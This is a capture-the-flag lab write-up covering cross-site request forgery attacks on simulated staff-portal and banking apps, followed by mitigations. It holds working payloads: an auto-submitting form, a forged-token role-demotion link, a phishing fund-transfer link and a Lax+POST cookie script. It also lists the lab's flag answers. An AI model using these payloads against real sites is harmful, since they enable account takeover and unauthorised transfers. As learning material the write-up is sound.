# Week 7 — Cross-Site Request Forgery (CSRF)

**Platform:** TryHackMe  
**Room:** MWR CyberSec Week 7 — Cross-Site Request Forgery  
**Date:** April 2026  
**Author:** KingTsonga  

---

## 📌 What is CSRF?

Cross-Site Request Forgery (CSRF) is an attack that tricks a logged-in user's browser into sending an unintended request to a web application they are already authenticated on.

Because browsers automatically attach session cookies to every request, the server can't tell the difference between a real user action and a forged one.

**For an attack to work, three conditions must exist:**
1. The victim must be logged in to the target application
2. The application must perform a state-changing action (e.g. updating settings)
3. The application must not verify the origin of the request

---

## 🎯 Target Applications

| Application | URL | Description |
|-------------|-----|-------------|
| StaffHub | `staffhub.thm:8080` | Internal employee portal |
| MyBank | `mybank.thm:8080` | Simulated banking platform |
| Mailbox | `mailbox.thm:8081` | Victim mail simulation |

---

## 🔥 Attacks Performed

### 1️⃣ Basic CSRF — Email Update (StaffHub)

**Vulnerability:** No CSRF protection on the email update endpoint.

The `/update_email.php` endpoint accepted a POST request with just an `email` parameter and no token or origin check.

![StaffHub Settings Page](screenshots/01-staffhub-settings-page.png)
*StaffHub settings page showing the vulnerable Change Email Address feature*

**Payload:**
```html
<form action="http://staffhub.thm:8080/update_email.php" method="POST" id="attack">
  <input type="hidden" name="email" value="attacker@evilmail.thm">
</form>
<script>document.getElementById("attack").submit();</script>
```

![Malicious Payload Created](screenshots/02-malicious-payload-created.png)
*Malicious settings.html payload created on the attacker server*

**Result:** When the authenticated victim visited the attacker's page, their email was silently changed.

![Flag - New Mail Who Dis](screenshots/03-flag-new-mail-who-dis.png)
*Flag captured after changing email to attacker@evilmail.thm*

![Flag - This One Was Special](screenshots/04-flag-this-one-was-special.png)
*Flag captured after changing email to special@evilmail.thm*

| Target Email | Flag |
|-------------|------|
| attacker@evilmail.thm | `MWR{New-Mail-Who-Dis}` |
| special@evilmail.thm | `MWR{This-one-was-special}` |

---

### 2️⃣ Weak CSRF Token — Role Demotion (StaffHub)

**Vulnerability:** CSRF token was just the Base64 encoding of the user's role — completely predictable.

The token `YWRtaW4=` decoded to `admin`. Since the token was predictable, the attacker could forge any request with a valid token.

An **image-based CSRF** attack was used, triggered via the `onmouseover` event:

```html
<img src="http://staffhub.thm:8080/images/logo.png"
  onmouseover="window.location.href=
  'http://staffhub.thm:8080/update_role.php?role=staff&csrf_token=YWRtaW4='">
```

**Result:** Victim's role was demoted from `admin` to `staff`.

![Flag - Demotion Day](screenshots/05-flag-demotion-day.png)
*Flag captured after demoting user from admin to staff using weak CSRF token*

| Action | Flag |
|--------|------|
| Role demoted | `MWR{Demotion-Day}` |

---

### 3️⃣ CSRF Fund Transfer (MyBank)

**Vulnerability:** The fund transfer endpoint accepted GET requests with no CSRF protection.

![Josh Mailbox Inbox](screenshots/06-josh-mailbox-inbox.png)
*Josh's mailbox showing the phishing emails used in the attack*

A malicious link was embedded in a phishing email sent to the victim:

```html
<a href="http://mybank.thm:8080/dashboard.php?to_account=GB82MYBANK5698&amount=1000">
  Click Here to Redeem
</a>
```

**Result:** When the authenticated victim clicked the link, funds were transferred to the attacker's account.

![Flag - For Profit](screenshots/07-flag-for-profit.png)
*Flag captured after successfully transferring funds from Josh's account*

![Flag - No More Profit](screenshots/08-flag-no-more-profit.png)
*CSRF token detection triggered on the secure version of the transfer endpoint*

| Action | Flag |
|--------|------|
| Funds transferred | `MWR{For-Profit}` |
| CSRF token detected (secure version) | `MWR{No-more-profit}` |

---

### 4️⃣ Weak CSRF Token — Password Change (MyBank)

**Vulnerability:** The password change form used a CSRF token that was the Base64 encoding of the user's bank account number.

**Token analysis:**

![CSRF Token in DevTools](screenshots/09-csrf-token-in-devtools.png)
*Browser DevTools showing the csrf-token cookie value*

![CyberChef Token Decoded](screenshots/10-cyberchef-token-decoded.png)
*CyberChef decoding the CSRF token — revealing Josh's account number GB82MYBANK5699*

- Token value: `R0I4Mk1ZQkFOSzU2OTk=`
- Decoded: `GB82MYBANK5699` (Josh's account number)

The attacker hosted a fake password change form on an attacker-controlled subdomain (`attacker.mybank.thm`), included the forged CSRF token, and auto-submitted it when the victim visited.

![Password Updated Successfully](screenshots/11-password-updated-successfully.png)
*Password successfully changed via CSRF attack*

![Curl Attacker Page Source](screenshots/12-curl-attacker-page-source.png)
*Curl output revealing the attacker's payload and the new password (GB82MYBANK5697)*

**Key findings:**
- Hidden field name: `csrf_token`
- Josh's updated password: `GB82MYBANK5697`

---

### 5️⃣ SameSite=Lax Cookie Exploit — Forced Logout (MyBank)

**Vulnerability:** The `logout` cookie was set with `SameSite=Lax`, which allows cookies to be sent during top-level GET navigations from external sites.

A simple link in a phishing email was enough to log the victim out:

```html
<a href="http://mybank.thm:8080/logout.php" target="_blank">Survey Link!</a>
```

- Logout cookie value: `7kRt2x9LpQyW`

![Flag - We See Your Attack](screenshots/13-flag-we-see-your-attack.png)
*CSRF logout detected when wrong cookie value was used*

| Action | Flag |
|--------|------|
| Josh logged out | `MWR{Bon-voyage}` |
| CSRF detected (wrong cookie value) | `MWR{We-see-your-attack}` |

---

### 6️⃣ Lax+POST Attack — Cookie Manipulation (MyBank)

**Vulnerability:** Chrome sends cookies with cross-site POST requests if the cookie was modified within the last 2 minutes.

**Attack chain:**
1. Victim logs in
2. Wait 2 minutes
3. Victim visits attacker's page
4. Page opens `logout.php` (updates `isBanned` cookie)
5. Within 1 second, POST request sent to `index.php` with `isBanned=true`
6. Chrome forwards the recently updated cookie — server accepts it

```javascript
function launchAttackSuccess(){
  let win = window.open("http://mybank.thm:8080/logout.php",'');
  setTimeout(function(){ win.close(); bank.submit() }, 1000)
}
```

![Flag - Ban Hammer](screenshots/14-flag-ban-hammer.png)
*isBanned successfully set to true via Lax+POST chain attack*

| Action | Flag |
|--------|------|
| isBanned set to true | `MWR{User-met-the-ban-hammer}` |

---

## 🚩 All Flags

| Action | Flag |
|--------|------|
| Email → attacker@evilmail.thm | `MWR{New-Mail-Who-Dis}` |
| Email → special@evilmail.thm | `MWR{This-one-was-special}` |
| Role demoted | `MWR{Demotion-Day}` |
| Funds transferred | `MWR{For-Profit}` |
| CSRF token detected | `MWR{No-more-profit}` |
| Josh logged out | `MWR{Bon-voyage}` |
| CSRF detected (wrong cookie) | `MWR{We-see-your-attack}` |
| isBanned = true | `MWR{User-met-the-ban-hammer}` |

---

## 🛡️ Mitigations

### For Developers
- ✅ Use **strong, unpredictable CSRF tokens** — never derived from user data
- ✅ Set cookies to **SameSite=Strict** for sensitive sessions
- ✅ Validate **Origin and Referer headers** on sensitive endpoints
- ✅ Implement **Content Security Policy (CSP)**
- ✅ Use the **Double Submit Cookie pattern** with secure random tokens
- ✅ Add **CAPTCHA** on critical actions

### For Pentesters
- 🔍 Test every state-changing endpoint regardless of HTTP method
- 🔍 Inspect all cookies for SameSite attributes
- 🔍 Decode CSRF tokens and check if they are predictable
- 🔍 Test CORS configuration for overly permissive headers
- 🔍 Test the Lax+POST 2-minute Chrome exception

---

## 📚 Resources

- [OWASP CSRF](https://owasp.org/www-community/attacks/csrf)
- [PortSwigger CSRF](https://portswigger.net/web-security/csrf)
- [MDN Web Docs — CSRF](https://developer.mozilla.org/en-US/docs/Web/Security/Attacks/CSRF)
- [Cloudflare — CSRF](https://www.cloudflare.com/en-gb/learning/security/threats/cross-site-request-forgery/)
- [PortSwigger — Bypassing SameSite](https://portswigger.net/web-security/csrf/bypassing-samesite-restrictions)
- [PortSwigger Labs](https://portswigger.net/web-security/all-labs#cross-site-request-forgery-csrf)
